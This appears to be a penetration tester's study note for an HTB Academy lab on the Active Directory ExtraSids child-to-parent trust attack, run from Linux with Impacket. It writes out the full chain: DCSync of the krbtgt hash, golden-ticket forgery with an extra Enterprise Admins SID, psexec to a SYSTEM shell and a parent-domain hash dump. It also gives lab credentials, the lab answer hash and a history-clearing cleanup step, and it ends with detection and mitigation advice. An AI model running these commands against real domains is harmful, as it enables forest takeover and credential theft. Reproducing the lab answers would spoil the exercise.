# Child → Parent Trust Attacks (ExtraSids) — Linux Forest Compromise
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised a child domain (e.g., Domain Admin) from a Linux attack host and need to escalate privileges to the parent/root domain (Enterprise Admins) within the same Active Directory forest.
>
> **FLOW:** EXTRACT CHILD KRBTGT → ENUMERATE CHILD SID & PARENT EA SID → FORGE GOLDEN TICKET (`impacket-ticketer`) → SET `KRB5CCNAME` → ACCESS PARENT DOMAIN
>
> **PRIMARY CHECKS:** `impacket-secretsdump` → `impacket-lookupsid` → `impacket-raiseChild` (Automated)
>
> **GOAL:** Exploit the lack of SID filtering across forest trust boundaries by injecting parent domain privileged SIDs into a forged Kerberos Golden Ticket, achieving complete forest compromise using cross-platform Python tools.

---

## 🎯 OBJECTIVE

Leverage the Impacket toolkit to execute Child → Parent trust attacks (ExtraSids) from a Linux environment. This approach provides the same forest-escalation capabilities as Windows-based tools (Mimikatz/Rubeus) but operates entirely from Linux, enabling cross-platform SID History exploitation and complete forest control without dropping Windows-native binaries.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# The ultimate automated approach: raiseChild.py
# Requires child domain admin credentials
impacket-raiseChild -target-exec 172.16.5.5 LOGISTICS.INLANEFREIGHT.LOCAL/htb-student_adm
```

## Manual

### Data Point Enumeration
```bash
# 1. Extract Child KRBTGT Hash (via DCSync)
impacket-secretsdump logistics.inlanefreight.local/htb-student_adm@172.16.5.240 -just-dc-user LOGISTICS/krbtgt
# Output: krbtgt:502:aad3b435b51404eeaad3b435b51404ee:9d765b482771505cbe97411065964d5f:::

# 2. Discover Child Domain SID
impacket-lookupsid logistics.inlanefreight.local/htb-student_adm@172.16.5.240 | grep "Domain SID"
# Output: [*] Domain SID is: S-1-5-21-2806153819-209893948-922872689

# 3. Enumerate Parent Enterprise Admins SID
impacket-lookupsid logistics.inlanefreight.local/htb-student_adm@172.16.5.5 | grep -B12 "Enterprise Admins"
# Output: 519: INLANEFREIGHT\Enterprise Admins (SidTypeGroup)
# Parent SID: S-1-5-21-3842939050-3880317879-2865463114
```

> [!CHECK]  
> **Required Data Points for ExtraSids:**
> 1. **KRBTGT Hash:** Child domain NTLM hash (e.g., `9d765b482771505cbe97411065964d5f`).
> 2. **Child Domain SID:** (e.g., `S-1-5-21-2806153819-209893948-922872689`).
> 3. **Target Username:** Arbitrary/fake name for the ticket (e.g., `hacker`).
> 4. **Child Domain FQDN:** (e.g., `LOGISTICS.INLANEFREIGHT.LOCAL`).
> 5. **Enterprise Admins SID:** Parent domain EA SID (e.g., `S-1-5-21-3842939050-3880317879-2865463114-519`).

---

# 🧭 02 — DECISION TREE

```text
                     CHILD DOMAIN COMPROMISED (Linux Host)
                          │
                          ▼
                 Choose Execution Method:
                    │           │
                 MANUAL      AUTOMATED
                    │           │
                    ▼           ▼
              Gather 5 Data   Execute 
              Points via      impacket-raiseChild
              Impacket tools      │
                    │             │
                    ▼             ▼
              Forge Ticket    Tool automates:
              (impacket-      - DC Discovery
              ticketer)       - SID Extraction
                    │         - KRBTGT Dump
                    ▼         - Ticket Creation
              Set KRB5CCNAME  - PSExec Shell
                    │             │
                    └──────┬──────┘
                           ▼
                 Access Parent Domain Controller
                 (impacket-psexec -k -no-pass)
                           │
                           ▼
                 Perform DCSync on Parent Domain
                 → COMPLETE FOREST COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Manual ExtraSids Execution

> [!WHEN]  
> You need granular control over the attack, are troubleshooting, or want to avoid the noise of a fully automated script.

### EXPLOIT
```bash
# 1. Create Golden Ticket with ExtraSids
impacket-ticketer -nthash 9d765b482771505cbe97411065964d5f \
  -domain LOGISTICS.INLANEFREIGHT.LOCAL \
  -domain-sid S-1-5-21-2806153819-209893948-922872689 \
  -extra-sid S-1-5-21-3842939050-3880317879-2865463114-519 \
  hacker

# Output: [*] Saving ticket in hacker.ccache

# 2. Set Kerberos credential cache environment variable
export KRB5CCNAME=hacker.ccache

# 3. Access parent domain controller via PSExec (Kerberos auth, no password)
impacket-psexec LOGISTICS.INLANEFREIGHT.LOCAL/hacker@academy-ea-dc01.inlanefreight.local -k -no-pass -target-ip 172.16.5.5

# Result: SYSTEM shell on parent domain DC
```

---

## Attack Vector 2 — Automated Execution (`raiseChild.py`)

> [!WHEN]  
> You have valid child domain admin credentials and want to execute the entire ExtraSids chain in a single, streamlined command.

### EXPLOIT
```bash
# Execute automated child → parent domain escalation
impacket-raiseChild -target-exec 172.16.5.5 LOGISTICS.INLANEFREIGHT.LOCAL/htb-student_adm

# Automated Workflow:
# 1. Finds child domain controller & forest FQDN
# 2. Retrieves Enterprise Admin SID
# 3. Extracts child KRBTGT credentials via DCSync
# 4. Creates Golden Ticket with ExtraSids internally
# 5. Authenticates to parent domain and extracts target user (e.g., Administrator)
# 6. Launches interactive PSExec shell
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question
*"Perform the ExtraSids attack to compromise the parent domain from the Linux attack host. After compromising the parent domain obtain the NTLM hash for the Domain Admin user `bross`. Submit this hash as your answer."*

### EXECUTE
```bash
# 1. SSH to Linux Attack Host
ssh htb-student@10.129.206.246  # Password: HTB_@cademy_stdnt!

# 2. Execute Automated Attack
raiseChild.py -target-exec 172.16.5.5 LOGISTICS.INLANEFREIGHT.LOCAL/htb-student_adm
# Password: HTB_@cademy_stdnt_admin!

# 3. Use extracted Administrator credentials to DCSync the parent domain
# (raiseChild.py outputs the parent Administrator hash, e.g., 88ad09182de639ccc6579eb0849751cf)
secretsdump.py inlanefreight.local/administrator@172.16.5.5 \
  -hashes aad3b435b51404eeaad3b435b51404ee:88ad09182de639ccc6579eb0849751cf \
  -just-dc | grep bross
```

### EXPECTED OUTPUT
```text
inlanefreight.local\bross:1179:aad3b435b51404eeaad3b435b51404ee:49a074a39dd0651f647e765c2cc794c7:::
```

> [!SUCCESS]  
> **Lab Answer:** `49a074a39dd0651f647e765c2cc794c7`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> ExtraSids attacks leave credential cache files on the attack host and generate cross-domain authentication logs on the target. Clean up local artifacts post-engagement.

### Cleanup Procedures
```bash
# 1. Unset the Kerberos credential cache variable
unset KRB5CCNAME

# 2. Delete the generated .ccache ticket file
rm -f hacker.ccache

# 3. Clear bash history to remove command-line credentials
history -c && history -w

# 4. (Target-side) If manual PSExec was used, the service binary may remain. 
# Impacket usually attempts cleanup, but verify no orphaned services exist.
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX EXTRASIDS WORKFLOW
│
├── 1. PREPARE
│    └── SSH to Linux attack host with child domain admin creds
│
├── 2. CHOOSE METHOD
│    ├── Automated: impacket-raiseChild (Fast, all-in-one)
│    └── Manual: secretsdump → lookupsid → ticketer → psexec
│
├── 3. EXECUTE
│    ├── If Manual: export KRB5CCNAME=ticket.ccache
│    └── Connect: impacket-psexec ... -k -no-pass
│
├── 4. ESCALATE
│    └── Run DCSync on parent domain to dump all hashes
│
└── 5. CLEANUP
     └── unset KRB5CCNAME → rm *.ccache → clear history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Dump Child KRBTGT** | `impacket-secretsdump domain/user@IP -just-dc-user domain/krbtgt` |
| **Get Child SID** | `impacket-lookupsid domain/user@IP \| grep "Domain SID"` |
| **Get Parent EA SID** | `impacket-lookupsid domain/user@Parent_IP \| grep -B12 "Enterprise Admins"` |
| **Forge ExtraSids Ticket** | `impacket-ticketer -nthash 2b576acbe6bcfda7294d6bd18041b8fe -domain <child> -domain-sid <child_sid> -extra-sid <parent_ea_sid> forend` |
| **Set Ticket Env Var** | `export KRB5CCNAME=forend.ccache` |
| **Access Parent DC** | `impacket-psexec domain/user@parent_dc -k -no-pass -target-ip 172.16.5.25` |
| **Automated Attack** | `impacket-raiseChild -target-exec <parent_ip> child.domain/user` |
| **DCSync Parent** | `impacket-secretsdump parent.domain/admin@parent_ip -hashes <lm>:<nt>` |

> [!CHECK]  
> **Impacket Prefix Note:** Modern Impacket installations (e.g., via `pip3 install impacket` or Kali/Parrot repos) use the `impacket-` prefix (e.g., `impacket-ticketer` instead of `ticketer.py`). Adjust commands based on your environment.

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **ExtraSids Injection** | Event ID 4769 (Kerberos TGS Request) showing SIDs from a different domain in the ticket's SID History field. | Enable **SID Filtering** on forest trusts (though disabled by default for intra-forest trusts, it can be manually enforced via `netdom`). |
| **Golden Ticket Usage** | Event ID 4769 with unusually long ticket lifetimes (e.g., 10 years) or mismatched PAC signatures. | Monitor for anomalous TGT/TGS request durations. Enforce strict Kerberos policies. |
| **Cross-Domain PSExec** | Event ID 4624 (Logon Type 3) and Event ID 7045 (Service Installation) from a child domain account to a parent DC. | Implement strict network segmentation. Monitor cross-domain authentication patterns and service creation on DCs. |
| **KRBTGT Compromise** | Event ID 4662 (Directory Service Access) for DCSync activity from non-DC accounts. | **Rotate the KRBTGT password twice** immediately upon suspicion of compromise to invalidate all existing Golden Tickets. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the trust exists."**
> 
> The vulnerability is **the implicit trust and lack of SID filtering within an Active Directory forest, which allows a compromised child domain administrator to forge authentication tokens that grant unrestricted access to the parent domain and all other child domains.**

> [!TLDR]  
> **1. Extract Child KRBTGT → 2. Enumerate Child SID & Parent EA SID → 3. Forge Ticket (`impacket-ticketer -extra-sid`) → 4. Set `KRB5CCNAME` → 5. Access Parent DC → 6. Unset & cleanup.**

> [!WARNING]  
> **Automation carries risk.** While `impacket-raiseChild` is highly effective, it performs multiple aggressive actions (DCSync, service creation) in rapid succession, generating significant noise. Understand the manual process first. Furthermore, the **only** definitive remediation for a suspected ExtraSids/Golden Ticket attack is to reset the child domain's KRBTGT account password **twice** to invalidate the forged ticket's cryptographic signature.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

